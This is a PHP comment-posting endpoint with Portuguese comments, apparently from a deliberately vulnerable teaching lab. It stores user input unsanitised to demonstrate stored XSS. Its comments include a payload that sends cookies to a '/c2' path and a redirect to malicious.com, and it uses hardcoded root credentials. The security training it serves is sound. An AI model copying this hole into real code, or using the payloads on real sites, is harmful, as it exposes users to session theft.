<?php
session_start();

// Define o cabeçalho para retornar JSON
header('Content-Type: application/json');

// Verifica se usuário está logado
if (!isset($_SESSION['user_id'])) {
  echo json_encode(['success' => false, 'error' => 'Usuário não autenticado']);
  exit;
}

// Conexão com o banco de dados
$conexao = mysqli_connect("db", "root", "root", "sqli");

// Verifica se houve erro na conexão
if (mysqli_connect_errno()) {
  echo json_encode(['success' => false, 'error' => 'Erro de conexão com o banco de dados']);
  exit;
}

// Verifica se é uma requisição POST
if ($_SERVER["REQUEST_METHOD"] == "POST") {
  $comentario = trim($_POST["comentario"] ?? '');
  
  if (empty($comentario)) {
    echo json_encode(['success' => false, 'error' => 'Comentário não pode estar vazio']);
    exit;
  }
  
  $usuario_id = $_SESSION['user_id'];
  $usuario_nome = $_SESSION['user_nome'];
  
  // ========================================
  // ❌ VULNERABILIDADE - XSS STORED (Armazenado)
  // ========================================
  // PROBLEMA CRÍTICO: Armazena input SEM sanitização
  // - HTML/JavaScript malicioso vai direto pro banco de dados
  // - Quando outros usuários visualizarem, payload executa
  // - Permite session hijacking via: <img src=x onerror="fetch('/c2?cookie='+document.cookie)">
  // - Permite redirecionamentos: <script>window.location='http://malicious.com'</script>
  // - Difere do XSS Reflected: fica PERMANENTE no sistema
  
  $query = "INSERT INTO comentarios (usuario_id, usuario_nome, comentario) VALUES (?, ?, ?)";
  $stmt = mysqli_prepare($conexao, $query);
  mysqli_stmt_bind_param($stmt, "iss", $usuario_id, $usuario_nome, $comentario);
  // ⚠️ DEVERIA usar: htmlspecialchars($comentario, ENT_QUOTES, 'UTF-8')
  // ========================================
  
  if (mysqli_stmt_execute($stmt)) {
    echo json_encode([
      'success' => true,
      'message' => 'Comentário publicado com sucesso!',
      'comentario_id' => mysqli_insert_id($conexao),
      'mode' => 'VULNERÁVEL - XSS Stored foi armazenado no banco!'
    ]);
  } else {
    echo json_encode([
      'success' => false, 
      'error' => 'Erro ao publicar comentário: ' . mysqli_stmt_error($stmt)
    ]);
  }
  
  mysqli_stmt_close($stmt);
} else {
  echo json_encode(['success' => false, 'error' => 'Método não permitido']);
}

mysqli_close($conexao);
?>
